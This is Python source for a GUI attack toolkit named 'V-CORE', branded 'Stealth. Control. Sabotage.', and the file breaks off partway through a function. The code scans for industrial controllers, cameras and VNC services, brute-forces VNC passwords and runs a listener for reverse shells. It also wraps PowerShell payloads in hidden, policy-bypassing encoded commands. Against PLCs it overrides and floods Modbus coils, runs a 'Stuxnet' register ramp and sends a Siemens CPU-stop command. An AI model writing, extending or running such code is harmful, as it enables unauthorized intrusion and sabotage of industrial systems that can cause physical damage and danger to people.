import customtkinter as ctk
import tkinter as tk
from tkinter import ttk, messagebox, filedialog, simpledialog
import threading
import asyncio
import asyncvnc
from PIL import Image, ImageTk
import socket
import concurrent.futures
from pymodbus.client import ModbusTcpClient
from colorama import Fore, Style, init
import queue
import os
import csv
import json
import random
from datetime import datetime
import networkx as nx
from matplotlib.figure import Figure
from matplotlib.backends.backend_tkagg import FigureCanvasTkAgg
import socks
import base64
import time
import cv2
import contextlib

init(autoreset=True)

# --- TEMA WARNA ---
ctk.set_appearance_mode("dark")
ctk.set_default_color_theme("dark-blue")

# Default Config
DEFAULT_CONFIG = {
    "proxy_ip": "",
    "proxy_port": "",
    "timeout": "1.0",
    "threads": "100",
    "modbus_unit_id": "1"
}

# Load custom wordlist if exists
if os.path.exists("vnc_wordlist.txt"):
    with open("vnc_wordlist.txt", "r") as f:
        VNC_WORDLIST = [line.strip() for line in f if line.strip()]
else:
    VNC_WORDLIST = ["", "admin", "password", "1234", "12345", "123456", "vnc", "root", "administrator"]

def print_banner():
    os.system('clear')
    print(f"""{Fore.RED}{Style.BRIGHT}
 ██▒   █▓ ▄▄▄       ▄████▄   ▒█████   ██▀███  ▓█████ 
▓██░   █▒▒████▄    ▒██▀ ▀█  ▒██▒  ██▒▓██ ▒ ██▒▓█   ▀ 
 ▓██  █▒░▒██  ▀█▄  ▒▓█    ▄ ▒██░  ██▒▓██ ░▄█ ▒▒███   
  ▒██ █░░░██▄▄▄▄██ ▒▓▓▄ ▄██▒▒██   ██░▒██▀▀█▄  ▒▓█  ▄ 
   ▒▀█░   ▓█   ▓██▒▒ ▓███▀ ░░ ████▓▒░░██▓ ▒██▒░▒████▒
   ░ ▐░   ▒▒   ▓▒█░░ ░▒ ▒  ░░ ▒░▒░▒░ ░ ▒▓ ░▒▓░░░ ▒░ ░
   ░ ░░    ▒   ▒▒ ░  ░  ▒     ░ ▒ ▒░   ░▒ ░ ▒░ ░ ░  ░
     ░░    ░   ▒   ░        ░ ░ ░ ▒    ░░   ░    ░   
      ░        ░   ░ ░          ░ ░     ░        ░  ░
{Style.RESET_ALL}
{Fore.CYAN}          [ V-CORE : Made By THEO ]
{Fore.YELLOW}          [ Stealth. Control. Sabotage. ]
""")

def obfuscate_payload(cmd):
    encoded = base64.b64encode(cmd.encode('utf-16le')).decode('utf-8')
    return f"powershell -NoP -NonI -W Hidden -Exec Bypass -EncodedCommand {encoded}"

# FIX VNC TIMEOUT CONTEXT MANAGER
@contextlib.asynccontextmanager
async def connect_with_timeout(ip, port, password, timeout=5.0):
    cm = asyncvnc.connect(ip, port=port, password=password)
    try:
        client = await asyncio.wait_for(cm.__aenter__(), timeout=timeout)
        yield client
    finally:
        await cm.__aexit__(None, None, None)

class C2Listener:
    def __init__(self, port, log_callback):
        self.port = port
        self.log = log_callback
        self.server = None
        self.client = None
        self.running = False

    def start(self):
        self.running = True
        threading.Thread(target=self._listen, daemon=True).start()

    def _listen(self):
        try:
            self.server = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            self.server.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
            self.server.bind(('0.0.0.0', self.port))
            self.server.listen(1)
            self.log(f"[*] C2 Listener started on port {self.port}...")
            
            self.client, addr = self.server.accept()
            self.log(f"[+] SHELL CAUGHT FROM {addr[0]}:{addr[1]}!")
            
            while self.running:
                data = self.client.recv(4096).decode('utf-8', errors='ignore')
                if not data: break
                self.log(data)
        except Exception as e:
            self.log(f"[-] Listener Error: {e}")

    def send(self, cmd):
        if self.client:
            try:
                self.client.send((cmd + "\n").encode('utf-8'))
            except: pass

    def stop(self):
        self.running = False
        if self.client: self.client.close()
        if self.server: self.server.close()


class VCoreHub(ctk.CTk):
    def __init__(self):
        super().__init__()
        self.title("V-CORE // Made By THEO")
        self.geometry("1500x950")
        
        self.config = self.load_config()
        self.proxies = [] 

        self.vnc_thread = None
        self.vnc_running = False
        self.vnc_queue = queue.Queue(maxsize=1) 
        self.vnc_client = None
        self.vnc_loop = None
        self.current_target_ip = None
        self.screenshot_taken = False
        self.is_flooding = False
        self.is_ramping = False
        self.is_graphing = False
        self.macro_recording = False
        self.macro_events = []
        self.c2_listener = None
        self.graph_values = []
        self.is_scanning = False
        self.scan_results_cache = []

        self.proxy_ip = ctk.StringVar(value=self.config.get("proxy_ip", ""))
        self.proxy_port = ctk.StringVar(value=self.config.get("proxy_port", ""))
        self.timeout_var = ctk.StringVar(value=self.config.get("timeout", "1.0"))
        self.threads_var = ctk.StringVar(value=self.config.get("threads", "100"))
        self.unit_id_var = ctk.StringVar(value=self.config.get("modbus_unit_id", "1"))

        style = ttk.Style()
        style.theme_use("default")
        style.configure("Treeview", background="#1a1a1a", foreground="white", fieldbackground="#1a1a1a", borderwidth=0)
        style.map('Treeview', background=[('selected', '#ff3366')])
        style.configure("Treeview.Heading", background="#222", foreground="white", relief="flat")

        self._setup_layout()
        self._build_all_tabs()
        self.update_vnc_canvas()
        self.refresh_gallery()
        self.protocol("WM_DELETE_WINDOW", self.on_close)

    def load_config(self):
        if os.path.exists("vcore_config.json"):
            try:
                with open("vcore_config.json", "r") as f:
                    return json.load(f)
            except: pass
        return DEFAULT_CONFIG.copy()

    def save_config(self):
        config = {
            "proxy_ip": self.proxy_ip.get(),
            "proxy_port": self.proxy_port.get(),
            "timeout": self.timeout_var.get(),
            "threads": self.threads_var.get(),
            "modbus_unit_id": self.unit_id_var.get()
        }
        with open("vcore_config.json", "w") as f:
            json.dump(config, f, indent=4)
        self.log("Settings saved to vcore_config.json")

    def on_close(self):
        self.log("Closing application...")
        if self.c2_listener: self.c2_listener.stop()
        self.vnc_running = False
        self.destroy()

    def _setup_layout(self):
        self.grid_columnconfigure(0, weight=1)
        self.grid_rowconfigure(0, weight=1)
        self.grid_rowconfigure(1, weight=0) 

        self.top_frame = ctk.CTkFrame(self, fg_color="transparent")
        self.top_frame.grid(row=0, column=0, sticky="nsew", padx=5, pady=5)
        self.top_frame.grid_columnconfigure(0, weight=1)
        self.top_frame.grid_rowconfigure(0, weight=1)

        self.main_paned = tk.PanedWindow(self.top_frame, orient="horizontal", bg="#1a1a1a", sashwidth=4)
        self.main_paned.pack(fill="both", expand=True)

        # --- KIRI (LOGO & TABVIEW) ---
        self.left_container = ctk.CTkFrame(self.main_paned, width=420, fg_color="transparent")
        self.main_paned.add(self.left_container)
        
        # LOGO V-CORE & THEO
        self.logo_label = ctk.CTkLabel(
            self.left_container, 
            text="V-CORE", 
            font=ctk.CTkFont(family="monospace", size=42, weight="bold"), 
            text_color="#ff3366"
        )
        self.logo_label.pack(pady=(15, 0))
        
        self.sub_label = ctk.CTkLabel(
            self.left_container, 
            text="Made By THEO", 
            font=ctk.CTkFont(family="monospace", size=14, weight="bold"), 
            text_color="#aaa"
        )
        self.sub_label.pack(pady=(0, 15))
        
        self.left_tabview = ctk.CTkTabview(self.left_container, width=420)
        self.left_tabview.pack(fill="both", expand=True, padx=5, pady=5)
        
        self.tab_ctrl = self.left_tabview.add("Scanner")
        self.tab_modbus = self.left_tabview.add("Modbus")
        self.tab_vnc = self.left_tabview.add("VNC & Payload")
        self.tab_c2 = self.left_tabview.add("C2 Listener")
        self.tab_set = self.left_tabview.add("Settings")

        # --- KANAN (VIEWERS) ---
        self.right_tabview = ctk.CTkTabview(self.main_paned, width=1000)
        self.main_paned.add(self.right_tabview)

        self.tab_view = self.right_tabview.add("VNC Viewer")
        self.tab_cctv = self.right_tabview.add("RTSP CCTV")
        self.tab_map = self.right_tabview.add("Network Map")
        self.tab_gal = self.right_tabview.add("Gallery")

        # --- BAWAH (LOG CONSOLE) ---
        self.log_frame = ctk.CTkFrame(self, height=100)
        self.log_frame.grid(row=1, column=0, sticky="nsew", padx=5, pady=(0, 5))
        self.log_console = ctk.CTkTextbox(self.log_frame, fg_color="black", text_color="#888", font=("monospace", 11))
        self.log_console.pack(fill="both", expand=True)

    def log(self, message):
        timestamp = datetime.now().strftime("%H:%M:%S")
        self.log_console.insert("end", f"[{timestamp}] {message}\n")
        self.log_console.see("end")

    def _build_all_tabs(self):
        self._build_ctrl_frame()
        self._build_modbus_frame()
        self._build_vnc_frame()
        self._build_c2_frame()
        self._build_settings_frame()
        
        self._build_vnc_viewer()
        self._build_cctv_tab()
        self._build_network_map()
        self._build_gallery()

    # ==========================================
    # 1. LEFT PANEL (TABS)
    # ==========================================
    def _build_ctrl_frame(self):
        self.subnet_entry = ctk.CTkEntry(self.tab_ctrl, placeholder_text="192.168.1")
        self.subnet_entry.insert(0, "192.168.1")
        self.subnet_entry.pack(fill="x", padx=10, pady=5)

        btn_frame = ctk.CTkFrame(self.tab_ctrl, fg_color="transparent")
        btn_frame.pack(fill="x", padx=10, pady=2)
        
        self.scan_btn = ctk.CTkButton(btn_frame, text="SCAN SUBNET", fg_color="#00ffcc", text_color="black", command=self.start_scan)
        self.scan_btn.pack(side="left", fill="x", expand=True, padx=(0,2))
        
        self.stop_btn = ctk.CTkButton(btn_frame, text="STOP", fg_color="#ff3366", state="disabled", command=self.stop_scan)
        self.stop_btn.pack(side="right", fill="x", expand=True, padx=(2,0))

        ctk.CTkButton(self.tab_ctrl, text="LOAD BULK LIST (.txt)", fg_color="#a855f7", command=self.load_bulk_scan).pack(fill="x", padx=10, pady=2)
        ctk.CTkButton(self.tab_ctrl, text="AUTO-CHECK VNC ACCESS", fg_color="#ffcc00", text_color="black", command=self.auto_check_vnc).pack(fill="x", padx=10, pady=5)
        
        export_frame = ctk.CTkFrame(self.tab_ctrl, fg_color="transparent")
        export_frame.pack(fill="x", padx=10, pady=2)
        ctk.CTkButton(export_frame, text="CSV", fg_color="#4ade80", text_color="black", command=self.export_csv, width=80).pack(side="left", expand=True, padx=(0,2))
        ctk.CTkButton(export_frame, text="HTML REPORT", fg_color="#4ade80", text_color="black", command=self.export_html).pack(side="right", expand=True, padx=(2,0))

        self.target_list = ttk.Treeview(self.tab_ctrl, columns=("IP", "Service"), show="headings", height=12)
        self.target_list.heading("IP", text="IP Address")
        self.target_list.heading("Service", text="Service")
        self.target_list.pack(fill="both", expand=True, padx=10, pady=5)
        self.target_list.bind("<<TreeviewSelect>>", self.on_target_select)
        
        self.target_list.tag_configure('vnc_ok', foreground='#00ffcc')
        self.target_list.tag_configure('vnc_fail', foreground='#ff3366')
        self.target_list.tag_configure('no_vnc', foreground='#888888')

        self.status_label = ctk.CTkLabel(self.tab_ctrl, text="Status: Idle", text_color="#888")
        self.status_label.pack(side="bottom", pady=5)

    def _build_modbus_frame(self):
        m_frame = ctk.CTkFrame(self.tab_modbus, fg_color="transparent")
        m_frame.pack(fill="x", padx=10, pady=5)
        ctk.CTkButton(m_frame, text="ACTIVATE", fg_color="#ffcc00", text_color="black", command=lambda: self.send_plc(0, True)).pack(side="left", expand=True, padx=2)
        ctk.CTkButton(m_frame, text="DEACTIVATE", fg_color="#ff3366", command=lambda: self.send_plc(0, False)).pack(side="right", expand=True, padx=2)
        
        ctk.CTkButton(self.tab_modbus, text="FINGERPRINT PLC", fg_color="#00ffcc", text_color="black", command=self.fingerprint_plc).pack(fill="x", padx=10, pady=2)
        ctk.CTkButton(self.tab_modbus, text="SCAN UNIT IDs (1-255)", fg_color="#00ffcc", text_color="black", command=self.scan_unit_ids).pack(fill="x", padx=10, pady=2)
        ctk.CTkButton(self.tab_modbus, text="FLOOD COILS (DOS)", fg_color="#ff3366", command=self.flood_coils).pack(fill="x", padx=10, pady=2)
        
        self.ramp_btn = ctk.CTkButton(self.tab_modbus, text="START SLOW RAMP", fg_color="#a855f7", command=self.toggle_ramp)
        self.ramp_btn.pack(fill="x", padx=10, pady=2)
        
        self.graph_btn = ctk.CTkButton(self.tab_modbus, text="START LIVE GRAPH", fg_color="#4ade80", text_color="black", command=self.toggle_graph)
        self.graph_btn.pack(fill="x", padx=10, pady=2)

        ctk.CTkButton(self.tab_modbus, text="FULL DUMP (0-1000)", fg_color="#00ffcc", text_color="black", command=self.full_dump).pack(fill="x", padx=10, pady=(10,2))
        
        self.reg_list = ttk.Treeview(self.tab_modbus, columns=("Addr", "Value"), show="headings", height=5)
        self.reg_list.heading("Addr", text="Addr")
        self.reg_list.heading("Value", text="Value")
        self.reg_list.pack(fill="x", padx=10, pady=2)
        self.reg_list.bind("<Double-1>", self.edit_register)
        ctk.CTkButton(self.tab_modbus, text="DUMP REGISTERS", fg_color="#888", command=self.dump_registers).pack(fill="x", padx=10, pady=2)

        s7_frame = ctk.CTkFrame(self.tab_modbus, fg_color="#2b0000") 
        s7_frame.pack(fill="x", padx=10, pady=10)
        ctk.CTkLabel(s7_frame, text="SIEMENS S7COMM", text_color="#ff3366", font=ctk.CTkFont(weight="bold")).pack(pady=2)
        ctk.CTkButton(s7_frame, text="SEND CPU STOP (KILL)", fg_color="#ff0000", hover_color="#990000", command=self.s7_stop).pack(fill="x", padx=10, pady=5)

    def _build_vnc_frame(self):
        ctk.CTkLabel(self.tab_vnc, text="VNC PAYLOAD", text_color="#ff3366", font=ctk.CTkFont(weight="bold")).pack(pady=5)
        
        ctk.CTkButton(self.tab_vnc, text="STOP VNC CONNECTION", fg_color="#ff0000", command=self.stop_vnc).pack(fill="x", padx=10, pady=5)

        ctk.CTkLabel(self.tab_vnc, text="Listener Port:", text_color="white").pack(anchor="w", padx=10)
        self.lport_entry = ctk.CTkEntry(self.tab_vnc)
        self.lport_entry.insert(0, "4444")
        self.lport_entry.pack(fill="x", padx=10, pady=2)
        
        ctk.CTkButton(self.tab_vnc, text="DROP PS SHELL", fg_color="#ff3366", command=self.trigger_drop_shell).pack(fill="x", padx=10, pady=5)

        ctk.CTkLabel(self.tab_vnc, text="Custom Payload (PowerShell):", text_color="white").pack(anchor="w", padx=10, pady=(10,0))
        self.payload_text = ctk.CTkTextbox(self.tab_vnc, height=60, fg_color="#222")
        self.payload_text.insert("1.0", "calc.exe")
        self.payload_text.pack(fill="x", padx=10, pady=2)
        ctk.CTkButton(self.tab_vnc, text="EXECUTE VIA VNC", fg_color="#ffcc00", text_color="black", command=self.trigger_custom_payload).pack(fill="x", padx=10, pady=5)

        ctk.CTkLabel(self.tab_vnc, text="Macro Recorder:", text_color="white").pack(anchor="w", padx=10, pady=(10,0))
        ctk.CTkButton(self.tab_vnc, text="START RECORDING", fg_color="#ffcc00", text_color="black", command=self.toggle_macro_record).pack(fill="x", padx=10, pady=2)
        ctk.CTkButton(self.tab_vnc, text="PLAY MACRO", fg_color="#00ffcc", text_color="black", command=self.play_macro).pack(fill="x", padx=10, pady=2)

    def _build_c2_frame(self):
        self.c2_console = ctk.CTkTextbox(self.tab_c2, fg_color="black", text_color="#00ffcc", font=("monospace", 12))
        self.c2_console.pack(fill="both", expand=True, padx=10, pady=5)
        
        frame = ctk.CTkFrame(self.tab_c2)
        frame.pack(fill="x", padx=10, pady=5)
        self.c2_entry = ctk.CTkEntry(frame, placeholder_text="Enter command...")
        self.c2_entry.pack(side="left", fill="x", expand=True, padx=(0,5))
        self.c2_entry.bind("<Return>", self.send_c2_command)
        ctk.CTkButton(frame, text="SEND", fg_color="#00ffcc", text_color="black", command=lambda: self.send_c2_command(None), width=60).pack(side="right")
        ctk.CTkLabel(self.tab_c2, text="Tip: Type '!pivot' to scan internal subnet", text_color="#888", font=("monospace", 10)).pack(pady=5)

    def _build_settings_frame(self):
        ctk.CTkLabel(self.tab_set, text="GLOBAL SETTINGS", text_color="#ff3366", font=ctk.CTkFont(weight="bold")).pack(pady=10)
        
        ctk.CTkLabel(self.tab_set, text="Proxy IP (Manual):", text_color="white").pack(anchor="w", padx=10)
        ctk.CTkEntry(self.tab_set, textvariable=self.proxy_ip).pack(fill="x", padx=10, pady=2)
        
        ctk.CTkLabel(self.tab_set, text="Proxy Port:", text_color="white").pack(anchor="w", padx=10)
        ctk.CTkEntry(self.tab_set, textvariable=self.proxy_port).pack(fill="x", padx=10, pady=2)

        ctk.CTkLabel(self.tab_set, text="Scan Timeout (Seconds):", text_color="white").pack(anchor="w", padx=10, pady=(10,0))
        ctk.CTkEntry(self.tab_set, textvariable=self.timeout_var).pack(fill="x", padx=10, pady=2)

        ctk.CTkLabel(self.tab_set, text="Scanning Threads (Workers):", text_color="white").pack(anchor="w", padx=10, pady=(10,0))
        ctk.CTkEntry(self.tab_set, textvariable=self.threads_var).pack(fill="x", padx=10, pady=2)

        ctk.CTkLabel(self.tab_set, text="Default Modbus Unit ID:", text_color="white").pack(anchor="w", padx=10, pady=(10,0))
        ctk.CTkEntry(self.tab_set, textvariable=self.unit_id_var).pack(fill="x", padx=10, pady=2)

        ctk.CTkButton(self.tab_set, text="LOAD PROXY LIST (.txt)", fg_color="#a855f7", command=self.load_proxies).pack(fill="x", padx=10, pady=(20,2))
        self.proxy_count_label = ctk.CTkLabel(self.tab_set, text="Proxies Loaded: 0", text_color="#888")
        self.proxy_count_label.pack()

        ctk.CTkButton(self.tab_set, text="SAVE CONFIGURATION", fg_color="#00ffcc", text_color="black", command=self.save_config).pack(fill="x", padx=10, pady=10)

    # ==========================================
    # 2. RIGHT PANEL (VIEWERS)
    # ==========================================
    def _build_vnc_viewer(self):
        self.vnc_canvas = tk.Canvas(self.tab_view, bg="black", highlightthickness=0)
        self.vnc_canvas.pack(fill="both", expand=True)
        
        self.vnc_canvas.bind("<Button-1>", lambda e: self.handle_vnc_mouse(e, 1, True))
        self.vnc_canvas.bind("<ButtonRelease-1>", lambda e: self.handle_vnc_mouse(e, 1, False))
        self.vnc_canvas.bind("<Button-3>", lambda e: self.handle_vnc_mouse(e, 3, True))
        self.vnc_canvas.bind("<ButtonRelease-3>", lambda e: self.handle_vnc_mouse(e, 3, False))
        self.vnc_canvas.bind("<Motion>", self.handle_vnc_motion)
        self.bind("<KeyPress>", lambda e: self.handle_vnc_key(e, True))
        self.bind("<KeyRelease>", lambda e: self.handle_vnc_key(e, False))

    def _build_cctv_tab(self):
        self.cctv_label = ctk.CTkLabel(self.tab_cctv, text="No RTSP Camera selected.", text_color="white", font=("monospace", 14))
        self.cctv_label.pack(fill="both", expand=True, padx=10, pady=10)

    def _build_network_map(self):
        self.map_fig = Figure(figsize=(5, 4), dpi=100, facecolor='#1a1a1a')
        self.map_ax = self.map_fig.add_subplot(111)
        self.map_ax.set_facecolor('#1a1a1a')
        self.map_ax.tick_params(colors='white')
        self.map_canvas = FigureCanvasTkAgg(self.map_fig, master=self.tab_map)
        self.map_canvas.get_tk_widget().pack(fill="both", expand=True)

    def _build_gallery(self):
        self.gallery_scroll = ctk.CTkScrollableFrame(self.tab_gal)
        self.gallery_scroll.pack(fill="both", expand=True)
        ctk.CTkButton(self.tab_gal, text="REFRESH GALLERY", command=self.refresh_gallery, fg_color="#a855f7").pack(side="bottom", fill="x", pady=5)

    # ==========================================
    # 3. PROXY & SCANNING LOGIC
    # ==========================================
    def load_proxies(self):
        filepath = filedialog.askopenfilename(title="Select Proxy List", filetypes=(("Text Files", "*.txt"), ("All Files", "*.*")))
        if not filepath: return
        try:
            with open(filepath, 'r') as f:
                self.proxies = [line.strip() for line in f if line.strip() and not line.startswith('#')]
            self.proxy_count_label.configure(text=f"Proxies Loaded: {len(self.proxies)}")
            self.log(f"Loaded {len(self.proxies)} proxies from file.")
        except Exception as e:
            self.log(f"Error loading proxies: {e}")

    def start_scan(self):
        target_input = self.subnet_entry.get().strip()
        if not target_input: return
        
        self.target_list.delete(*self.target_list.get_children())
        self.scan_results_cache = []
        targets = [target_input] if target_input.count('.') == 3 else [f"{target_input}.{i}" for i in range(1, 255)]
        
        self.is_scanning = True
        self.scan_btn.configure(state="disabled")
        self.stop_btn.configure(state="normal")
        self.status_label.configure(text=f"Scanning...", text_color="#ffcc00")
        self.log(f"Starting scan on {len(targets)} targets...")
        
        threading.Thread(target=self._execute_scan, args=(targets,), daemon=True).start()

    def load_bulk_scan(self):
        filepath = filedialog.askopenfilename(title="Select Target List", filetypes=(("Text Files", "*.txt"), ("All Files", "*.*")))
        if not filepath: return
        
        try:
            with open(filepath, 'r') as f:
                targets = [line.strip() for line in f if line.strip() and not line.startswith('#')]
            
            if not targets:
                messagebox.showwarning("Empty", "The selected file contains no valid IPs.")
                return
                
            self.target_list.delete(*self.target_list.get_children())
            self.scan_results_cache = []
            self.is_scanning = True
            self.scan_btn.configure(state="disabled")
            self.stop_btn.configure(state="normal")
            self.status_label.configure(text=f"Scanning Bulk...", text_color="#ffcc00")
            self.log(f"Starting bulk scan on {len(targets)} targets...")
            
            threading.Thread(target=self._execute_scan, args=(targets,), daemon=True).start()
            
        except Exception as e:
            self.log(f"Error reading file: {e}")

    def stop_scan(self):
        self.is_scanning = False
        self.status_label.configure(text="Stopping scan...", text_color="#ff3366")
        self.stop_btn.configure(state="disabled")
        self.log("Scan stopped by user.")

    def _execute_scan(self, targets):
        px_ip, px_port = self.proxy_ip.get().strip(), self.proxy_port.get().strip()
        
        try: timeout_val = float(self.timeout_var.get())
        except: timeout_val = 1.0
        
        try: max_workers = int(self.threads_var.get())
        except: max_workers = 100

        def try_connect(ip, port, timeout):
            if self.proxies:
                try:
                    proxy_str = random.choice(self.proxies)
                    p_host, p_port = proxy_str.split(':')
                    s = socks.socksocket()
                    s.set_proxy(socks.SOCKS5, p_host, int(p_port))
                    s.settimeout(timeout)
                    try:
                        s.connect((ip, port))
                        return True
                    except:
                        return False
                    finally:
                        s.close()
                except: return False
            elif px_ip and px_port:
                try:
                    s = socks.socksocket()
                    s.set_proxy(socks.SOCKS5, px_ip, int(px_port))
                    s.settimeout(timeout)
                    try:
                        s.connect((ip, port))
                        return True
                    except:
                        return False
                    finally:
                        s.close()
                except: return False
            else:
                try:
                    with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as s:
                        s.settimeout(timeout)
                        return s.connect_ex((ip, port)) == 0
                except:
                    return False

        def check_host(ip):
            if not self.is_scanning: return None
            open_services = []
            protocols = {502: "Modbus", 102: "S7comm", 20000: "DNP3", 44818: "EtherNet/IP", 554: "RTSP Camera"}
            
            for port, name in protocols.items():
                if try_connect(ip, port, timeout_val): open_services.append(name)
                if not self.is_scanning: return None
            
            vnc_ports = []
            for port in range(5900, 5906):
                if try_connect(ip, port, timeout_val): vnc_ports.append(str(port))
                if not self.is_scanning: return None
                
            if vnc_ports: open_services.append(f"VNC({','.join(vnc_ports)})")
            return (ip, " | ".join(open_services)) if open_services else None

        with concurrent.futures.ThreadPoolExecutor(max_workers=max_workers) as executor:
            futures = {executor.submit(check_host, ip): ip for ip in targets}
            for future in concurrent.futures.as_completed(futures):
                if not self.is_scanning: break
                res = future.result()
                if res:
                    ip, services = res
                    self.scan_results_cache.append(res)
                    tag = 'vnc_ok' if "VNC" in services else ('no_vnc' if "RTSP" in services else '')
                    self.after(0, lambda ip=ip, services=services, tag=tag: self.target_list.insert("", "end", values=(ip, services), tags=(tag,)))
                    
        if self.is_scanning: 
            self.after(0, lambda: self.status_label.configure(text="Scan Complete.", text_color="#00ffcc"))
            self.log("Scan Complete.")
        else: 
            self.after(0, lambda: self.status_label.configure(text="Scan Stopped.", text_color="#ff3366"))
            
        self.is_scanning = False
        self.after(0, lambda: self.scan_btn.configure(state="normal"))
        self.after(0, lambda: self.stop_btn.configure(state="disabled"))
        self.after(0, self.plot_network_map)

    def export_csv(self):
        if not self.scan_results_cache: return
        filepath = filedialog.asksaveasfilename(defaultextension=".csv", filetypes=[("CSV Files", "*.csv")])
        if not filepath: return
        with open(filepath, 'w', newline='', encoding='utf-8') as f:
            writer = csv.writer(f)
            writer.writerow(["IP Address", "Services"])
            for row in self.scan_results_cache:
                writer.writerow(row)
        self.log(f"CSV Saved to {os.path.basename(filepath)}")

    def export_html(self):
        if not self.scan_results_cache: return
        filepath = filedialog.asksaveasfilename(defaultextension=".html", filetypes=[("HTML Files", "*.html")])
        if not filepath: return
        
        rows = "".join([f"<tr><td>{ip}</td><td>{svc}</td></tr>" for ip, svc in self.scan_results_cache])
        html = f"""<html><head><style>
        body {{ background: #111; color: #eee; font-family: monospace; padding: 20px; }}
        table {{ width: 100%; border-collapse: collapse; }}
        th, td {{ border: 1px solid #444; padding: 10px; text-align: left; }}
        th {{ background: #222; color: #ff3366; }}
        </style></head><body>
        <h1>V-Core Scan Report</h1><p>Generated: {datetime.now()}</p>
        <table><tr><th>IP Address</th><th>Services</th></tr>{rows}</table></body></html>"""
        
        with open(filepath, 'w', encoding='utf-8') as f:
            f.write(html)
        self.log(f"HTML Report Saved to {os.path.basename(filepath)}")

    def auto_check_vnc(self):
        children = self.target_list.get_children()
        if not children: return
        self.status_label.configure(text="Auto-checking VNC...", text_color="#ffcc00")
        self.log("Starting VNC auto-check...")
        
        def worker():
            async def test_host(item_id, ip, services):
                if "VNC" not in services or "[LOCKED]" in services or "[UNLOCKED]" in services: return
                try: port = int(services.split("VNC(")[1].split(")")[0].split(",")[0])
                except: return
                
                self.log(f"Testing VNC {ip}:{port}...")
                success = False
                for pwd in VNC_WORDLIST:
                    try:
                        async with connect_with_timeout(ip, port, pwd, timeout=4.0) as client:
                            success = True
                            self.log(f"[+] VNC ACCESS GRANTED: {ip} (Pass: '{pwd}')")
                            break
                    except Exception:
                        pass
                
                if success: self.after(0, lambda: self.target_list.item(item_id, values=(ip, services + " [UNLOCKED]"), tags=('vnc_ok',)))
                else: 
                    self.log(f"[-] VNC Failed: {ip} (All passwords rejected)")
                    self.after(0, lambda: self.target_list.item(item_id, values=(ip, services + " [LOCKED]"), tags=('vnc_fail',)))
            
            async def run_all():
                tasks = [test_host(child, *self.target_list.item(child)['values']) for child in children]
                await asyncio.gather(*tasks)
                self.after(0, lambda: self.status_label.configure(text="Auto-check complete.", text_color="#00ffcc"))
                self.log("VNC auto-check complete.")
            asyncio.run(run_all())
        threading.Thread(target=worker, daemon=True).start()

    def plot_network_map(self):
        self.map_ax.clear()
        G = nx.Graph()
        G.add_node("Attacker", node_color='red', node_size=1000)
        children = self.target_list.get_children()
        if not children:
            self.map_ax.text(0.5, 0.5, "No targets", color="white", ha="center", va="center")
            self.map_canvas.draw(); return

        color_map = {'UNLOCKED': 'green', 'LOCKED': 'red', 'Modbus': 'orange', 'RTSP': 'cyan'}
        for child in children:
            ip, services = self.target_list.item(child)['values']
            color = 'grey'
            for svc, col in color_map.items():
                if svc in services: color = col; break
            G.add_node(ip, node_color=color, node_size=500)
            G.add_edge("Attacker", ip)
            
        pos = nx.spring_layout(G, seed=42)
        nx.draw(G, pos, ax=self.map_ax, with_labels=True, node_color=[G.nodes[n]['node_color'] for n in G.nodes()], node_size=500, font_size=8, font_color="white")
        self.map_canvas.draw()

    # ==========================================
    # 4. MODBUS / S7 LOGIC
    # ==========================================
    def get_unit_id(self):
        try: return int(self.unit_id_var.get())
        except: return 1

    def scan_unit_ids(self):
        if not self.current_target_ip: return
        self.log(f"Scanning Modbus Unit IDs on {self.current_target_ip}...")
        
        def _scan():
            client = ModbusTcpClient(self.current_target_ip, port=502)
            if client.connect():
                found = []
                for uid in range(1, 256):
                    try:
                        res = client.read_coils(0, 1, slave=uid)
                        if not res.isError():
                            found.append(uid)
                            self.log(f"[+] Found Modbus Unit ID: {uid}")
                    except Exception:
                        pass 
                client.close()
                if not found:
                    self.log("[-] No specific Unit IDs found.")
            else:
                self.log("[-] Failed to connect to PLC.")
        threading.Thread(target=_scan, daemon=True).start()

    def send_plc(self, coil, state):
        if not self.current_target_ip: return
        uid = self.get_unit_id()
        try:
            client = ModbusTcpClient(self.current_target_ip, port=502)
            if client.connect():
                client.write_coil(coil, state, slave=uid)
                self.log(f"Override: Coil {coil} = {int(state)} (UID: {uid})")
                self.status_label.configure(text=f"Override: Coil {coil} = {int(state)}", text_color="#00ffcc")
                client.close()
        except Exception as e:
            self.log(f"Modbus Error: {e}")

    def fingerprint_plc(self):
        if not self.current_target_ip: return
        uid = self.get_unit_id()
        self.log(f"Fingerprinting {self.current_target_ip} (UID: {uid})...")
        try:
            client = ModbusTcpClient(self.current_target_ip, port=502)
            if client.connect():
                res = client.read_device_information(read_code=1, object_id=0, slave=uid)
                if not res.isError():
                    info_str = "".join([f"{res.information[i]}: {res.information[i+1].decode('utf-8', errors='ignore') if isinstance(res.information[i+1], bytes) else res.information[i+1]}\n" for i in range(0, len(res.information), 2)])
                    messagebox.showinfo("PLC Fingerprint", info_str)
                    self.log(f"Fingerprint Success:\n{info_str}")
                else: 
                    self.log("Failed to read device info.")
                client.close()
        except Exception as e: self.log(f"Fingerprint Error: {e}")

    def flood_coils(self):
        if not self.current_target_ip: return
        uid = self.get_unit_id()
        self.is_flooding = True
        self.log(f"FLOODING COILS on {self.current_target_ip}...")
        def _flood():
            client = ModbusTcpClient(self.current_target_ip, port=502)
            if client.connect():
                for i in range(2000):
                    if not self.is_flooding: break
                    client.write_coil(i % 100, bool(i % 2), slave=uid)
            client.close()
            self.log("Flood stopped.")
        threading.Thread(target=_flood, daemon=True).start()

    def toggle_ramp(self):
        if not self.current_target_ip: return
        uid = self.get_unit_id()
        if self.is_ramping:
            self.is_ramping = False
            self.ramp_btn.configure(text="START SLOW RAMP", fg_color="#a855f7")
            self.log("Ramp stopped.")
        else:
            self.is_ramping = True
            self.ramp_btn.configure(text="STOP RAMP", fg_color="#ff3366")
            self.log(f"Starting STUXNET Ramp on {self.current_target_ip}...")
            def _ramp():
                client = ModbusTcpClient(self.current_target_ip, port=502)
                if client.connect():
                    for val in range(0, 999):
                        if not self.is_ramping: break
                        client.write_register(1, val, slave=uid)
                        time.sleep(1)
                client.close()
            threading.Thread(target=_ramp, daemon=True).start()

    def toggle_graph(self):
        if not self.current_target_ip: return
        uid = self.get_unit_id()
        if self.is_graphing:
            self.is_graphing = False
            self.graph_btn.configure(text="START LIVE GRAPH", fg_color="#4ade80")
        else:
            self.is_graphing = True
            self.graph_values = []
